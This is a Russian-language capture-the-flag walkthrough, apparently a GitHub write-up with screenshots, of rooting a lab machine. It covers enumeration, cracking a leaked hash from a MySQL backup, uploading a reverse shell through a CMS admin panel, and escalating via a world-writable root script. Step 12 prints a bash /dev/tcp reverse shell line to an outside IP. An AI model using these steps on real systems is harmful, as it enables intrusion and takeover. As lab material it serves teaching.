<img width="1530" height="281" alt="1" src="https://github.com/user-attachments/assets/acc2cac6-2fc7-49d4-98ff-e40b3c1b1c5d" />

1. Проверка nmap

<img width="1513" height="496" alt="2" src="https://github.com/user-attachments/assets/7addb5c0-c225-4d09-850e-175fa44444b8" />

2. Открыты 2 порта 22 и 80, при переходе на 80 вижу страницу апач, решаю проверить дополнительные директории

<img width="1521" height="430" alt="3" src="https://github.com/user-attachments/assets/e1799895-b5f0-4323-9ab9-58b4b3ef089c" />

3. На найденной директории лежит сайт, поэтому проверяю его на наличие директорий

<img width="1527" height="523" alt="1" src="https://github.com/user-attachments/assets/a3496f68-c6c5-4792-9fb7-b575fcaf3f87" />

4. Найдено несколько директорий все их осмотрел в директории /inc обнаружил каталог mysql_backup в котором находился файл 	mysql_bakup_20191129023059-1.5.1.sql, который я скачал и открыл. В файле я уведел, что создается таблица и запоолняется данными. Указан пользователь manager с паролем 42f749ade7f9e195bf475f37a44cafcb
<img width="657" height="484" alt="1" src="https://github.com/user-attachments/assets/e956d1c8-7f90-4f68-9799-d28ad7fcd9b4" />

5. Пароль скорее всего захэширован, поэтому используя любой онлай душифратор пробую узнать его содержимое

<img width="1444" height="103" alt="2" src="https://github.com/user-attachments/assets/81843fc5-a473-4a28-afb2-fcbacd0a45ad" />

6. Теперь есть пользователь и пароль осталось найти куда их использовать. При поиске директорий была так же найдена директория as на которой находится форма регистрации, пробую туда внести полученные логин и пароль

<img width="1097" height="588" alt="1" src="https://github.com/user-attachments/assets/e9077be6-335c-4576-a616-9b0649603ee0" />

7. Получилось попасть на админку конструктора сайтов, осталось найти способ загрузить туда файл с реверс шеллом. В ходе исследования выяснил, что возможна добавление файла во вкладке Ads и файл появляется в папке /ads в директории inc 
<img width="1527" height="510" alt="1" src="https://github.com/user-attachments/assets/d687f7dc-8134-469a-b3b1-62ecb7c74091" />

<img width="598" height="318" alt="1" src="https://github.com/user-attachments/assets/a1a9cf6b-6c74-433b-afc2-ab4909663544" />

8. Создаю реверс шелл, но при создании указывают, что сгенерирповать надо не в файл, а в текст на экран с помощью ключа -f raw. Полученный реверс копирую и загружаю на сайт жертвы

<img width="1524" height="209" alt="1" src="https://github.com/user-attachments/assets/ee0cc60a-85c5-4e7e-8b37-9713be388743" />

<img width="584" height="350" alt="1" src="https://github.com/user-attachments/assets/14cc5754-f9d6-4edb-adf3-1e4f53650a2a" />

9. Запускаю msfconsol и настраиваю слушатель

<img width="837" height="505" alt="1" src="https://github.com/user-attachments/assets/284816cf-8e47-48af-bb7a-c7b95b529c48" />

10. Запускаем файл реверс шелла и получаем вход, проверяем кто мы - пользователь data

<img width="610" height="107" alt="1" src="https://github.com/user-attachments/assets/c9c6d9fa-d9c6-4891-b547-f18791d741a7" />

11. Командой sudo -l проверяю что мне доступно и вижу, что с правами судо исполняется файл /home/itguy/backup.pl, смотрю что в нем и вижу что он запускает другой скрипт /etc/copy.sh причем скрипт запускается от имени рута и любой пользователь может вносить изменения

<img width="777" height="175" alt="1" src="https://github.com/user-attachments/assets/da222e58-81b5-4538-b4e7-4817ea610a9d" />

12. Вношу изменения в файл /etc/copy.sh добавляя реверс шелл echo "bash -c \"bash -i >& /dev/tcp/10.23.152.115/4444 0>&1\"" >> /etc/copy.sh

<img width="790" height="156" alt="1" src="https://github.com/user-attachments/assets/dad5d932-05d1-4aa8-b2c3-285c442a1a62" />

13. Запускаю слушатель на своей машине на порту 4444

<img width="393" height="63" alt="1" src="https://github.com/user-attachments/assets/f90dd857-609e-48ca-9e77-1c6b1ffe6675" />

14. Клмандой sudo -u root /usr/bin/perl /home/itguy/backup.pl  запускаю для исполнения файл и на слушателе у меня появляется root

<img width="706" height="116" alt="1" src="https://github.com/user-attachments/assets/fbdd3bef-bd21-456b-a0d1-10426ad4d436" />

<img width="675" height="167" alt="2" src="https://github.com/user-attachments/assets/85f3a185-4d98-4ba3-bc49-d9d1bfe2005d" />

15. В домашней папке рута нахожу флаг рута, в домашней папке пользователя нахожу флаг пользователя

<img width="1204" height="436" alt="1" src="https://github.com/user-attachments/assets/37697028-63b5-416a-b62e-cffcbb726fb1" />

  